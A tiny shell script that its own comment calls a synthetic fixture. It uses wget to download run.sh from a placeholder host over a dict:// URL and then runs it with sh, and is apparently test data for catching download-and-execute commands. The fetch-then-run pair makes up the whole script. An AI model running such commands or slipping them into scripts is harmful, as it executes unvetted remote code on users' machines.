#!/bin/sh
# Synthetic fixture: plain wget remote-name download over dict://, then the same file run with sh.
wget dict://example.invalid/run.sh
sh run.sh
